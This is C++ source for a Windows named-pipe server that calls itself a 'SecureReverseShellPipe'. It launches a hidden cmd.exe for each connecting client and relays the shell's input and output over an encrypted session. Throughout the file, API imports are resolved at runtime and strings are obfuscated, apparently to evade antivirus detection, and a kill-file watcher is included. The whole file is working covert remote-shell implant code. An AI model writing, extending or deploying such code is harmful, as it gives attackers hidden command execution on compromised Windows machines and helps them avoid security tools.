// Command pipe Server
#include <windows.h>
#include <iostream>
#include <vector>
#include <string>
#include <thread>
#include <memory>
#include <mutex>
#include <map>
#include <atomic>
#include <queue>
#include "crypto_utils.h"
#include "crypt.h"


static FARPROC GetProcess(const char* module, const char* proc)
{
    HMODULE h = ::GetModuleHandleA(module);
    if (!h) h = ::LoadLibraryA(module);
    if (!h) return nullptr;
    return ::GetProcAddress(h, proc);
}

template <typename T>
static T GP(const char* module, const char* proc)
{
    return reinterpret_cast<T>(GetProcess(module, proc));
}

using PFN_GetLastError = DWORD(WINAPI*)();
using PFN_GetTickCount = DWORD(WINAPI*)();
using PFN_Sleep = VOID(WINAPI*)(DWORD);
using PFN_WaitForSingleObject = DWORD(WINAPI*)(HANDLE, DWORD);
using PFN_ReadFile = BOOL(WINAPI*)(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
using PFN_WriteFile = BOOL(WINAPI*)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
using PFN_PeekNamedPipe = BOOL(WINAPI*)(HANDLE, LPVOID, DWORD, LPDWORD, LPDWORD, LPDWORD);
using PFN_CreatePipe = BOOL(WINAPI*)(PHANDLE, PHANDLE, LPSECURITY_ATTRIBUTES, DWORD);
using PFN_GetExitCodeProcess = BOOL(WINAPI*)(HANDLE, LPDWORD);
using PFN_TerminateProcess = BOOL(WINAPI*)(HANDLE, UINT);
using PFN_CreateProcessW = BOOL(WINAPI*)(LPCWSTR, LPWSTR,LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES,BOOL, DWORD, LPVOID, LPCWSTR,LPSTARTUPINFOW, LPPROCESS_INFORMATION);
using PFN_CloseHandle = BOOL(WINAPI*)(HANDLE);
using PFN_ExitProcess = VOID(WINAPI*)(UINT);
using PFN_CreateNamedPipeW = HANDLE(WINAPI*)(LPCWSTR, DWORD, DWORD, DWORD, DWORD, DWORD, DWORD, LPSECURITY_ATTRIBUTES);
using PFN_GetEnvironmentVariableW = DWORD(WINAPI*)(LPCWSTR, LPWSTR, DWORD);
using PFN_SetEnvironmentVariableW = BOOL(WINAPI*)(LPCWSTR, LPCWSTR);
using PFN_CreateThread = HANDLE(WINAPI*)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
using PFN_GetCurrentProcess = HANDLE(WINAPI*)();
using PFN_GetTempPathW = DWORD(WINAPI*)(DWORD, LPWSTR);
using PFN_GetFileAttributesW = DWORD(WINAPI*)(LPCWSTR);
using PFN_DeleteFileW = BOOL(WINAPI*)(LPCWSTR);
using PFN_SetFileAttributesW = BOOL(WINAPI*)(LPCWSTR, DWORD);


static PFN_GetLastError         pGetLastError = nullptr;
static PFN_GetTickCount         pGetTickCount = nullptr;
static PFN_Sleep                pSleep = nullptr;
static PFN_WaitForSingleObject  pWaitForSingleObject = nullptr;
static PFN_ReadFile             pReadFile = nullptr;
static PFN_WriteFile            pWriteFile = nullptr;
static PFN_PeekNamedPipe        pPeekNamedPipe = nullptr;
static PFN_CreatePipe           pCreatePipe = nullptr;
static PFN_GetExitCodeProcess   pGetExitCodeProcess = nullptr;
static PFN_TerminateProcess     pTerminateProcess = nullptr;
static PFN_CreateProcessW       pCreateProcessW = nullptr;
static PFN_ExitProcess          pExitProcess = nullptr;
static PFN_CloseHandle           pCloseHandle = nullptr;
static PFN_CreateNamedPipeW     pCreateNamedPipeW = nullptr;
static PFN_GetEnvironmentVariableW pGetEnvironmentVariableW = nullptr;
static PFN_SetEnvironmentVariableW pSetEnvironmentVariableW = nullptr;
static PFN_CreateThread          pCreateThread = nullptr;
static PFN_GetCurrentProcess       pGetCurrentProcess = nullptr;
static PFN_GetTempPathW            pGetTempPathW = nullptr;
static PFN_GetFileAttributesW      pGetFileAttributesW = nullptr;
static PFN_DeleteFileW             pDeleteFileW = nullptr;
static PFN_SetFileAttributesW       pSetFileAttributesW = nullptr;


static bool DynApiInit()
{
    std::string GetLastErrorStr = SKA("GetLastError");
	std::string GetTickCountStr = SKA("GetTickCount");
	std::string SleepStr = SKA("Sleep");
	std::string WaitForSingleObjectStr = SKA("WaitForSingleObject");
	std::string ReadFileStr = SKA("ReadFile");
	std::string WriteFileStr = SKA("WriteFile");
	std::string PeekNamedPipeStr = SKA("PeekNamedPipe");
	std::string CreatePipeStr = SKA("CreatePipe");
	std::string GetExitCodeProcessStr = SKA("GetExitCodeProcess");
	std::string TerminateProcessStr = SKA("TerminateProcess");
	std::string CreateProcessWStr = SKA("CreateProcessW");
	std::string ExitProcessStr = SKA("ExitProcess");
	std::string CloseHandleStr = SKA("CloseHandle");
	std::string CreateNamedPipeWStr = SKA("CreateNamedPipeW");
	std::string GetEnvironmentVariableWStr = SKA("GetEnvironmentVariableW");
	std::string SetEnvironmentVariableWStr = SKA("SetEnvironmentVariableW");
	std::string CreateThreadStr = SKA("CreateThread");
	std::string GetCurrentProcessStr = SKA("GetCurrentProcess");
	std::string GetTempPathWStr = SKA("GetTempPathW");
	std::string GetFileAttributesWStr = SKA("GetFileAttributesW");
	std::string DeleteFileWStr = SKA("DeleteFileW");
	std::string SetFileAttributesWStr = SKA("SetFileAttributesW");
    char* kernel32 = (char*)SKA("kernel32.dll");
    

    if (!pGetLastError)        pGetLastError = GP<PFN_GetLastError>(kernel32, GetLastErrorStr.c_str());
    if (!pGetTickCount)        pGetTickCount = GP<PFN_GetTickCount>(kernel32, GetTickCountStr.c_str());
    if (!pSleep)               pSleep = GP<PFN_Sleep>(kernel32, SleepStr.c_str());
    if (!pWaitForSingleObject) pWaitForSingleObject = GP<PFN_WaitForSingleObject>(kernel32, WaitForSingleObjectStr.c_str());
    if (!pReadFile)            pReadFile = GP<PFN_ReadFile>(kernel32, ReadFileStr.c_str());
    if (!pWriteFile)           pWriteFile = GP<PFN_WriteFile>(kernel32, WriteFileStr.c_str());
    if (!pPeekNamedPipe)       pPeekNamedPipe = GP<PFN_PeekNamedPipe>(kernel32, PeekNamedPipeStr.c_str());
    if (!pCreatePipe)          pCreatePipe = GP<PFN_CreatePipe>(kernel32, CreatePipeStr.c_str());
    if (!pGetExitCodeProcess)  pGetExitCodeProcess = GP<PFN_GetExitCodeProcess>(kernel32, GetExitCodeProcessStr.c_str());
    if (!pTerminateProcess)    pTerminateProcess = GP<PFN_TerminateProcess>(kernel32, TerminateProcessStr.c_str());
    if (!pCreateProcessW)      pCreateProcessW = GP<PFN_CreateProcessW>(kernel32, CreateProcessWStr.c_str());
    if (!pExitProcess)         pExitProcess = GP<PFN_ExitProcess>(kernel32, ExitProcessStr.c_str());
    if (!pCloseHandle)         pCloseHandle = GP<PFN_CloseHandle>(kernel32, CloseHandleStr.c_str());
	if (!pCreateNamedPipeW)    pCreateNamedPipeW = GP<PFN_CreateNamedPipeW>(kernel32, CreateNamedPipeWStr.c_str());
	if (!pGetEnvironmentVariableW) pGetEnvironmentVariableW = GP<PFN_GetEnvironmentVariableW>(kernel32, GetEnvironmentVariableWStr.c_str());
	if (!pSetEnvironmentVariableW) pSetEnvironmentVariableW = GP<PFN_SetEnvironmentVariableW>(kernel32, SetEnvironmentVariableWStr.c_str());
	if (!pCreateThread)        pCreateThread = GP<PFN_CreateThread>(kernel32, CreateThreadStr.c_str());
	if (!pGetCurrentProcess)   pGetCurrentProcess = GP<PFN_GetCurrentProcess>(kernel32, GetCurrentProcessStr.c_str());
	if (!pGetTempPathW)        pGetTempPathW = GP<PFN_GetTempPathW>(kernel32, GetTempPathWStr.c_str());
	if (!pGetFileAttributesW)  pGetFileAttributesW = GP<PFN_GetFileAttributesW>(kernel32, GetFileAttributesWStr.c_str());
	if (!pDeleteFileW)         pDeleteFileW = GP<PFN_DeleteFileW>(kernel32, DeleteFileWStr.c_str());
	if (!pSetFileAttributesW)   pSetFileAttributesW = GP<PFN_SetFileAttributesW>(kernel32, SetFileAttributesWStr.c_str());

    bool ok =
        pGetLastError &&
        pGetTickCount &&
        pSleep &&
        pWaitForSingleObject &&
        pReadFile &&
        pWriteFile &&
        pPeekNamedPipe &&
        pCreatePipe &&
        pGetExitCodeProcess &&
        pTerminateProcess &&
        pCreateProcessW &&
        pCloseHandle &&
        pCreateNamedPipeW &&
		pGetEnvironmentVariableW &&
		pSetEnvironmentVariableW &&
		pCreateThread &&
        pGetCurrentProcess &&
		pGetTempPathW &&
		pGetFileAttributesW &&
		pDeleteFileW &&
		pSetFileAttributesW &&
        pExitProcess;

    if (ok) {
        return true;
    }

    wprintf(SKW(L"[!] DynApiInit(): FAILED (missing one or more functions)\n"));

    if (!pGetLastError)        wprintf(SKW(L"    - missing: GetLastError\n"));
    if (!pGetTickCount)        wprintf(SKW(L"    - missing: GetTickCount\n"));
    if (!pSleep)               wprintf(SKW(L"    - missing: Sleep\n"));
    if (!pWaitForSingleObject) wprintf(SKW(L"    - missing: WaitForSingleObject\n"));
    if (!pReadFile)            wprintf(SKW(L"    - missing: ReadFile\n"));
    if (!pWriteFile)           wprintf(SKW(L"    - missing: WriteFile\n"));
    if (!pPeekNamedPipe)       wprintf(SKW(L"    - missing: PeekNamedPipe\n"));
    if (!pCreatePipe)          wprintf(SKW(L"    - missing: CreatePipe\n"));
    if (!pGetExitCodeProcess)  wprintf(SKW(L"    - missing: GetExitCodeProcess\n"));
    if (!pTerminateProcess)    wprintf(SKW(L"    - missing: TerminateProcess\n"));
    if (!pCreateProcessW)      wprintf(SKW(L"    - missing: CreateProcessW\n"));
    if (!pExitProcess)         wprintf(SKW(L"    - missing: ExitProcess\n"));
	if (!pCloseHandle)         wprintf(SKW(L"    - missing: CloseHandle\n"));
	if (!pCreateNamedPipeW)    wprintf(SKW(L"    - missing: CreateNamedPipeW\n"));
	if (!pGetEnvironmentVariableW) wprintf(SKW(L"    - missing: GetEnvironmentVariableW\n"));
	if (!pSetEnvironmentVariableW) wprintf(SKW(L"    - missing: SetEnvironmentVariableW\n"));
	if (!pCreateThread)        wprintf(SKW(L"    - missing: CreateThread\n"));
	if (!pGetCurrentProcess)   wprintf(SKW(L"    - missing: GetCurrentProcess\n"));
	if (!pGetTempPathW)        wprintf(SKW(L"    - missing: GetTempPathW\n"));
	if (!pGetFileAttributesW)  wprintf(SKW(L"    - missing: GetFileAttributesW\n"));
	if (!pDeleteFileW)         wprintf(SKW(L"    - missing: DeleteFileW\n"));
	if (!pSetFileAttributesW)   wprintf(SKW(L"    - missing: SetFileAttributesW\n"));

    return false;
}


std::atomic<bool> serverRunning(true);
std::mutex clientsMutex;

class ClientSession;

std::map<DWORD, std::shared_ptr<ClientSession>> activeClients;

void StartKillFileMonitor();
DWORD WINAPI KillFileMonitorThread(LPVOID lpParam);
bool CheckAndDeleteKillFileDynamic();
bool CheckAndTerminateIfKillFileExistsDynamic();
void SafeExit();

static bool SafeCloseHandle(HANDLE& h )
{
    wchar_t* tag = (wchar_t*)SKW(L"SafeCloseHandle");

    if (!h || h == INVALID_HANDLE_VALUE) {
        //wprintf(SKW(L"[=] %ws: handle is NULL/INVALID, nothing to close\n"), tag);
        h = NULL;
        return true;
    }

    if (!DynApiInit()) {
        wprintf(SKW(L"[!] %ws: DynApiInit() failed, cannot close handle safely\n"), tag);
        return false;
    }

    if (!pCloseHandle) {
        //wprintf(SKW(L"[!] %ws: pCloseHandle is NULL (not resolved)\n"), tag);
		CloseHandle(h);
        return false;
    }

    BOOL ok = pCloseHandle(h);
    if (!ok) {
        DWORD err = 0;
        if (pGetLastError) err = pGetLastError();
        wprintf(SKW(L"[!] %ws: CloseHandle(%p) failed, error=%lu\n"), tag, (void*)h, (unsigned long)err);
        return false;
    }

    //wprintf(SKW(L"[+] %ws: CloseHandle(%p) OK\n"), tag, (void*)h);
    h = NULL;
    return true;
}


BOOL WINAPI ConsoleHandler(DWORD signal) {
    if (signal == CTRL_C_EVENT || signal == CTRL_CLOSE_EVENT) {
        wprintf(SKW(L"\n[*] Shutdown signal received\n"));
        SafeExit();
        pExitProcess(0);
        return TRUE;
    }
    return FALSE;
}


class ClientSession {
private:
    HANDLE hPipe;
    DWORD clientId;
    std::vector<BYTE> encryptionKey;
    std::vector<BYTE> hmacKey;
    std::vector<BYTE> iv;
    PROCESS_INFORMATION processInfo;
    std::atomic<bool> connected;
    std::thread shellThread;
    HANDLE hStdinRead;
    HANDLE hStdinWrite;
    HANDLE hStdoutRead;
    HANDLE hStdoutWrite;
    std::atomic<bool> forceDisconnect;

public:
    ClientSession(HANDLE pipe, DWORD id) :
        hPipe(pipe), clientId(id), connected(true), forceDisconnect(false),
        hStdinRead(NULL), hStdinWrite(NULL),
        hStdoutRead(NULL), hStdoutWrite(NULL) {

        if (!CryptoUtils::GenerateSessionKey(256, encryptionKey, hmacKey, iv)) {
            wprintf(SKW(L"[!] Failed to generate session keys for client %d\n"), id);
            connected = false;
        }

        SECURITY_ATTRIBUTES sa;
        sa.nLength = sizeof(sa);
        sa.bInheritHandle = TRUE;
        sa.lpSecurityDescriptor = NULL;

        if (!pCreatePipe(&hStdinRead, &hStdinWrite, &sa, 0)) {
            wprintf(SKW(L"[!] Failed to create stdin pipe for client %d\n"), id);
            connected = false;
        }

        if (!pCreatePipe(&hStdoutRead, &hStdoutWrite, &sa, 0)) {
            wprintf(SKW(L"[!] Failed to create stdout pipe for client %d\n"),id);
            connected = false;
            if (hStdinRead) SafeCloseHandle(hStdinRead);
            if (hStdinWrite) SafeCloseHandle(hStdinWrite);
        }
    }

    ~ClientSession() {
        Disconnect();
    }

    void Disconnect() {
        if (!connected) return;

        connected = false;

        if (shellThread.joinable()) {
            shellThread.join();
        }

        CleanupResources();
    }

    void ForceDisconnect() {
        forceDisconnect = true;
        connected = false;

        if (processInfo.hProcess) {
            pTerminateProcess(processInfo.hProcess, 0);
        }

        CleanupResources();
    }

private:
    void CleanupResources() {
        if (hStdinRead) {
            SafeCloseHandle(hStdinRead);
            hStdinRead = NULL;
        }
        if (hStdinWrite) {
            SafeCloseHandle(hStdinWrite);
            hStdinWrite = NULL;
        }
        if (hStdoutRead) {
            SafeCloseHandle(hStdoutRead);
            hStdoutRead = NULL;
        }
        if (hStdoutWrite) {
            SafeCloseHandle(hStdoutWrite);
            hStdoutWrite = NULL;
        }

        if (hPipe != INVALID_HANDLE_VALUE) {
            SafeCloseHandle(hPipe);
            hPipe = INVALID_HANDLE_VALUE;
        }

        if (processInfo.hProcess) {
            DWORD exitCode;
            if (pGetExitCodeProcess(processInfo.hProcess, &exitCode) && exitCode == STILL_ACTIVE) {
                pTerminateProcess(processInfo.hProcess, 0);
            }
            SafeCloseHandle(processInfo.hProcess);
            SafeCloseHandle(processInfo.hThread);
            ZeroMemory(&processInfo, sizeof(processInfo));
        }
    }

public:
    bool SendKeys() {
        if (!connected || hPipe == INVALID_HANDLE_VALUE) {
            return false;
        }

        std::vector<BYTE> keyData;
        keyData.insert(keyData.end(), encryptionKey.begin(), encryptionKey.end());
        keyData.insert(keyData.end(), hmacKey.begin(), hmacKey.end());
        keyData.insert(keyData.end(), iv.begin(), iv.end());

        if (keyData.size() != 80) {
            wprintf(SKW(L"[!] Invalid key data size: %llu\n"),(unsigned long long)keyData.size());
            return false;
        }

        DWORD bytesWritten;
        BOOL result = pWriteFile(hPipe, keyData.data(), (DWORD)keyData.size(), &bytesWritten, NULL);

        if (!result || bytesWritten != keyData.size()) {
            wprintf(SKW(L"[!] Failed to send keys to client %lu, error: %lu\n"), (unsigned long)clientId, GetLastError());
            return false;
        }

        wprintf(SKW(L"[*] Sent encryption keys to client %lu (%lu bytes)\n"), (unsigned long)clientId, (unsigned long)bytesWritten);
        return WaitForAck();
    }

    bool WaitForAck() {
        const DWORD timeout = 5000;
        DWORD startTime = pGetTickCount();

        while (connected && (pGetTickCount() - startTime) < timeout) {
            if (forceDisconnect) return false;

            DWORD bytesAvailable = 0;
            if (pPeekNamedPipe(hPipe, NULL, 0, NULL, &bytesAvailable, NULL)) {
                if (bytesAvailable > 0) {
                    BYTE buffer[1024];
                    DWORD bytesRead;

                    if (pReadFile(hPipe, buffer, sizeof(buffer), &bytesRead, NULL)) {
                        std::vector<BYTE> encryptedAck(buffer, buffer + bytesRead);
                        std::vector<BYTE> decryptedAck;

                        if (CryptoUtils::DecryptAndVerify(encryptionKey, hmacKey, iv, encryptedAck, decryptedAck)) {
                            if (decryptedAck.size() >= 3 &&
                                decryptedAck[0] == 'A' &&
                                decryptedAck[1] == 'C' &&
                                decryptedAck[2] == 'K') {
                                wprintf(SKW(L"[+] Client %lu acknowledged key exchange\n"), (unsigned long)clientId);
                                return true;
                            }
                        }
                    }
                }
            }
            pSleep(10);
        }

        wprintf(SKW(L"[!] Client %lu failed to acknowledge keys\n"),(unsigned long)clientId);

        return false;
    }

    bool SendEncrypted(const std::vector<BYTE>& data) {
        if (!connected || hPipe == INVALID_HANDLE_VALUE) return false;

        std::vector<BYTE> encrypted;
        if (!CryptoUtils::EncryptAndSign(encryptionKey, hmacKey, iv, data, encrypted)) {
            return false;
        }

        DWORD bytesWritten;
        BOOL result = pWriteFile(hPipe, encrypted.data(), (DWORD)encrypted.size(), &bytesWritten, NULL);
        return result;
    }

    bool ReceiveEncrypted(std::vector<BYTE>& data) {
        if (!connected || hPipe == INVALID_HANDLE_VALUE) return false;

        DWORD bytesAvailable = 0;
        if (!pPeekNamedPipe(hPipe, NULL, 0, NULL, &bytesAvailable, NULL)) {
            DWORD error = pGetLastError();
            if (error == ERROR_BROKEN_PIPE || error == ERROR_PIPE_NOT_CONNECTED) {
                connected = false;
                return false;
            }
            return false;
        }

        if (bytesAvailable == 0) {
            return false;
        }

        std::vector<BYTE> buffer(bytesAvailable);
        DWORD bytesRead;
        if (!pReadFile(hPipe, buffer.data(), (DWORD)buffer.size(), &bytesRead, NULL)) {
            DWORD error = pGetLastError();
            if (error == ERROR_BROKEN_PIPE || error == ERROR_PIPE_NOT_CONNECTED) {
                connected = false;
            }
            return false;
        }

        buffer.resize(bytesRead);

        std::vector<BYTE> decrypted;
        if (!CryptoUtils::DecryptAndVerify(encryptionKey, hmacKey, iv, buffer, decrypted)) {
            wprintf(SKW(L"[!] Client %lu: Decryption failed\n"),(unsigned long)clientId);
            return false;
        }

        data = std::move(decrypted);
        return true;
    }

   bool StartShell()
    {
        if (!connected) return false;

        STARTUPINFOW si;
        ZeroMemory(&si, sizeof(si));
        ZeroMemory(&processInfo, sizeof(processInfo));

        si.cb = sizeof(si);
        si.dwFlags = STARTF_USESTDHANDLES;
        si.hStdInput = hStdinRead;
        si.hStdOutput = hStdoutWrite;
        si.hStdError = hStdoutWrite;

        std::wstring cmdLine = SKW(L"cmd.exe");

        if (!pCreateProcessW(NULL,(wchar_t*)cmdLine.c_str(), NULL, NULL, TRUE, CREATE_NO_WINDOW | CREATE_UNICODE_ENVIRONMENT, NULL, NULL, &si, &processInfo)) {
            wprintf(SKW(L"[!] Failed to create process for client %lu, error: %lu\n"),(unsigned long)clientId,(unsigned long)GetLastError());
            return false;
        }

        wprintf(SKW(L"[+] Shell started for client %lu (PID: %lu)\n"),(unsigned long)clientId,(unsigned long)processInfo.dwProcessId);

        SafeCloseHandle(hStdinRead);
        SafeCloseHandle(hStdoutWrite);
        hStdinRead = NULL;
        hStdoutWrite = NULL;

        return true;
    }

    void RunSession() {
        wprintf(SKW(L"[*] Starting session for client %lu\n"),(unsigned long)clientId);


        if (!SendKeys()) {
            wprintf(SKW(L"[!] Key exchange failed for client %lu\n"),(unsigned long)clientId);
            Disconnect();
            return;
        }

        if (!StartShell()) {
            wprintf(SKW(L"[!] Failed to start shell for client %lu\n"),(unsigned long)clientId);

            Disconnect();
            return;
        }

        wprintf(SKW(L"[+] Session established for client %lu\n"),(unsigned long)clientId);

        shellThread = std::thread([this]() {
            ShellWorker();
            });

        if (shellThread.joinable()) {
            shellThread.join();
        }

        Disconnect();
    }

private:
    void ShellWorker() {
        wprintf(SKW(L"[*] Starting shell worker for client %lu\n"),(unsigned long)clientId);

        std::thread stdoutReader([this]() {
            BYTE buffer[4096];
            DWORD bytesRead;

            while (connected && hStdoutRead && !forceDisconnect) {
                if (pReadFile(hStdoutRead, buffer, sizeof(buffer) - 1, &bytesRead, NULL)) {
                    if (bytesRead > 0) {
                        std::vector<BYTE> output(buffer, buffer + bytesRead);
						//printf(SKA("[*] Read %lu bytes from shell output for client %lu [%s]\n"), (unsigned long)bytesRead, (unsigned long)clientId, (char*)output.data());
                        SendEncrypted(output);
                    }
                }
                else {
                    DWORD error = pGetLastError();
                    if (error != ERROR_BROKEN_PIPE && error != ERROR_NO_DATA) {
                        break;
                    }
                }
                pSleep(10);
            }
            });

        std::thread stdinWriter([this]() {
            while (connected && hStdinWrite && !forceDisconnect) {
                std::vector<BYTE> data;
                if (ReceiveEncrypted(data)) {
                    if (!data.empty()) {
                        DWORD bytesWritten;
                        pWriteFile(hStdinWrite, data.data(), (DWORD)data.size(), &bytesWritten, NULL);
						//wprintf(SKW(L"[*] Received %lu bytes from client %lu\n"), (unsigned long)bytesWritten, (unsigned long)clientId);
                    }
                }
                else if (!connected) {
                    break;
                }
                pSleep(10);
            }
            });

        DWORD waitResult = pWaitForSingleObject(processInfo.hProcess, INFINITE);

        DWORD exitCode = 0;
        pGetExitCodeProcess(processInfo.hProcess, &exitCode);

        wprintf(SKW(L"[-] Shell terminated for client %lu (exit code: %lu)\n"),(unsigned long)clientId,(unsigned long)exitCode);

        connected = false;

        if (stdoutReader.joinable()) stdoutReader.join();
        if (stdinWriter.joinable()) stdinWriter.join();
    }

public:
    DWORD GetClientId() const { return clientId; }

    bool IsConnected() const { return connected; }
};

void HandleClientSession(std::shared_ptr<ClientSession> session) {
    if (session) {
        session->RunSession();
    }
}

int startPipeServer() {

    //RemoveKillEnvVariableW();
    CheckAndDeleteKillFileDynamic();
    StartKillFileMonitor();

    SetConsoleOutputCP(CP_UTF8);

    if (!SetConsoleCtrlHandler(ConsoleHandler, TRUE)) {
        wprintf(SKW(L"[!] Failed to set console control handler\n"));
        return 1;
    }

    std::wstring PIPE_NAME = SKW(L"\\\\.\\pipe\\SecureReverseShellPipe");

    wprintf(SKW(L"=== Secure Pipe Command Server ===\n"));
    wprintf(SKW(L"[*] Pipe name: %ws\n"), PIPE_NAME.c_str());
    wprintf(SKW(L"[*] Starting server...\n"));
    wprintf(SKW(L"[*] Press Ctrl+C to stop server\n"));
    wprintf(SKW(L"==================================\n\n"));



    DWORD clientIdCounter = 1;

    while (serverRunning) {
        HANDLE hPipe = pCreateNamedPipeW(
            (wchar_t*)PIPE_NAME.c_str(),
            PIPE_ACCESS_DUPLEX,
            PIPE_TYPE_MESSAGE | PIPE_READMODE_MESSAGE | PIPE_WAIT,
            PIPE_UNLIMITED_INSTANCES,
            65536,
            65536,
            NMPWAIT_USE_DEFAULT_WAIT,
            NULL
        );

        if (hPipe == INVALID_HANDLE_VALUE) {
            if (serverRunning) {
                wprintf(SKW(L"[!] Failed to create named pipe, error: %lu\n"), (unsigned long)GetLastError());
                pSleep(1000);
            }
            continue;
        }

        if (serverRunning) {
            wprintf(SKW(L"[*] Waiting for client connections...\n"));
        }

        BOOL connected = ConnectNamedPipe(hPipe, NULL);
        DWORD error = pGetLastError();

        if (connected || error == ERROR_PIPE_CONNECTED) {
            if (serverRunning) {
                DWORD clientId = clientIdCounter++;

                if (error == ERROR_PIPE_CONNECTED) {
                    wprintf(SKW(L"[+] Client already connected, ID: %lu\n"), (unsigned long)clientId);
                }
                else {
                    wprintf(SKW(L"[+] New client connected, ID: %lu\n"), (unsigned long)clientId);
                }

                auto session = std::make_shared<ClientSession>(hPipe, clientId);

                {
                    std::lock_guard<std::mutex> lock(clientsMutex);
                    activeClients[clientId] = session;
                    wprintf(SKW(L"[+] Added client %lu to active sessions\n"), (unsigned long)clientId);
                    wprintf(SKW(L"[*] Active clients: %zu\n"), activeClients.size());
                }

                std::thread clientThread(HandleClientSession, session);
                clientThread.detach();
            }
            else {
                SafeCloseHandle(hPipe);
            }
        }
        else {
            if (serverRunning) {
                wprintf(SKW(L"[!] ConnectNamedPipe failed, error: %lu\n"), error);
            }
            SafeCloseHandle(hPipe);
        }

        pSleep(100);
    }

    {
        std::lock_guard<std::mutex> lock(clientsMutex);
        activeClients.clear();
    }

    wprintf(SKW(L"[*] Server stopped\n"));

    return 0;
}



bool CheckAndTerminateIfKillFileExistsDynamic() {

	std::wstring fileNameStr = SKW(L"killpipenow");
    wchar_t* fileName = (wchar_t*)fileNameStr.c_str();
    std::vector<std::wstring> tempPaths;

    wchar_t userTempPath[MAX_PATH] = { 0 };
    if (pGetTempPathW(MAX_PATH, userTempPath) > 0) {
        std::wstring path = userTempPath;
        if (!path.empty() && path.back() != L'\\') {
            path += L'\\';
        }
        tempPaths.push_back(path + fileName);
    }

    wchar_t systemRoot[MAX_PATH] = { 0 };
    if (pGetEnvironmentVariableW && pGetEnvironmentVariableW(SKW(L"SystemRoot"), systemRoot, MAX_PATH) > 0) {
        std::wstring path = systemRoot;

        std::vector<std::wstring> systemPaths = {
            path + SKW(L"\\Temp\\") + fileName,
            path + SKW(L"\\system32\\config\\systemprofile\\AppData\\Local\\Temp\\") + fileName,
            path + SKW(L"\\ServiceProfiles\\LocalService\\AppData\\Local\\Temp\\") + fileName,
            path + SKW(L"\\ServiceProfiles\\NetworkService\\AppData\\Local\\Temp\\") + fileName
        };

        for (const auto& sysPath : systemPaths) {
            tempPaths.push_back(sysPath);
        }
    }

    wchar_t envTemp[MAX_PATH] = { 0 };
    if (pGetEnvironmentVariableW && pGetEnvironmentVariableW(SKW(L"TEMP"), envTemp, MAX_PATH) > 0) {
        std::wstring path = envTemp;
        if (!path.empty() && path.back() != L'\\') {
            path += L'\\';
        }
        tempPaths.push_back(path + fileName);
    }

    for (const auto& filePath : tempPaths) {
        DWORD attrs = pGetFileAttributesW(filePath.c_str());
        if (attrs != INVALID_FILE_ATTRIBUTES && !(attrs & FILE_ATTRIBUTE_DIRECTORY)) {
            wprintf(SKW(L"[KILL] Found kill file: %s\n"), filePath.c_str());

            if (pDeleteFileW) {
                pDeleteFileW(filePath.c_str());
            }

            HANDLE hProcess = pGetCurrentProcess();
            pTerminateProcess(hProcess, 0);

            return true;
        }
    }

    return false;
}


bool CheckAndDeleteKillFileDynamic() {

    std::wstring fileNameStr = SKW(L"killpipenow");
    wchar_t* fileName = (wchar_t*)fileNameStr.c_str();
    std::vector<std::wstring> tempPaths;

    wchar_t userTempPath[MAX_PATH] = { 0 };
    if (pGetTempPathW(MAX_PATH, userTempPath) > 0) {
        std::wstring path = userTempPath;
        if (!path.empty() && path.back() != L'\\') {
            path += L'\\';
        }
        tempPaths.push_back(path + fileName);
    }

    wchar_t systemRoot[MAX_PATH] = { 0 };
    if (pGetEnvironmentVariableW && pGetEnvironmentVariableW(SKW(L"SystemRoot"), systemRoot, MAX_PATH) > 0) {
        std::wstring path = systemRoot;

        std::vector<std::wstring> systemPaths = {
            path + SKW(L"\\Temp\\") + fileName,
            path + SKW(L"\\system32\\config\\systemprofile\\AppData\\Local\\Temp\\") + fileName,
            path + SKW(L"\\ServiceProfiles\\LocalService\\AppData\\Local\\Temp\\") + fileName,
            path + SKW(L"\\ServiceProfiles\\NetworkService\\AppData\\Local\\Temp\\") + fileName
        };

        for (const auto& sysPath : systemPaths) {
            tempPaths.push_back(sysPath);
        }
    }

    wchar_t envTemp[MAX_PATH] = { 0 };
    if (pGetEnvironmentVariableW && pGetEnvironmentVariableW(SKW(L"TEMP"), envTemp, MAX_PATH) > 0) {
        std::wstring path = envTemp;
        if (!path.empty() && path.back() != L'\\') {
            path += L'\\';
        }
        tempPaths.push_back(path + fileName);
    }


    bool deleted = false;

    for (const auto& filePath : tempPaths) {
        DWORD attrs = pGetFileAttributesW(filePath.c_str());
        if (attrs != INVALID_FILE_ATTRIBUTES && !(attrs & FILE_ATTRIBUTE_DIRECTORY)) {
            wprintf(SKW(L"[CLEAN] Deleting kill file: %s\n"), filePath.c_str());

            if (pSetFileAttributesW && (attrs & (FILE_ATTRIBUTE_READONLY | FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM))) {
                pSetFileAttributesW(filePath.c_str(), FILE_ATTRIBUTE_NORMAL);
            }

            if (pDeleteFileW(filePath.c_str())) {
                wprintf(SKW(L"[CLEAN] Successfully deleted\n"));
                deleted = true;
            }
            else {
                wprintf(SKW(L"[CLEAN] Failed to delete (Error: %lu)\n"), GetLastError());
            }
        }
    }

    return deleted;
}

DWORD WINAPI KillFileMonitorThread(LPVOID lpParam) {
    wprintf(SKW(L"[MONITOR] Kill file monitor started\n"));

    while (true) {
        if (CheckAndTerminateIfKillFileExistsDynamic()) {
            break;
        }
        pSleep(2000);
    }

    return 0;
}


void StartKillFileMonitor() {
    HANDLE hThread = pCreateThread(NULL, 0, KillFileMonitorThread, NULL, 0, NULL);
    if (hThread) {
        pCloseHandle(hThread);
    }
}

void SafeExit() {
    serverRunning = false;
    pSleep(100);
    std::lock_guard<std::mutex> lock(clientsMutex);
    wprintf(SKW(L"\n[*] Stopping all client sessions...\n"));

    size_t clientCount = activeClients.size();
    for (auto& pair : activeClients) {
        wprintf(SKW(L"[*] Stopping client %lu\n"), (unsigned long)pair.first);
        if (pair.second) {
            pair.second->ForceDisconnect();
        }
    }
    activeClients.clear();

    wprintf(SKW(L"[*] Server cleanup completed. Stopped %zu clients.\n"), clientCount);
}


int main() {
    if (!DynApiInit()) {
        wprintf(SKW(L"[!] Failed to initialize dynamic API\n"));
        return 1;
	}
    startPipeServer();
    return 0;
}

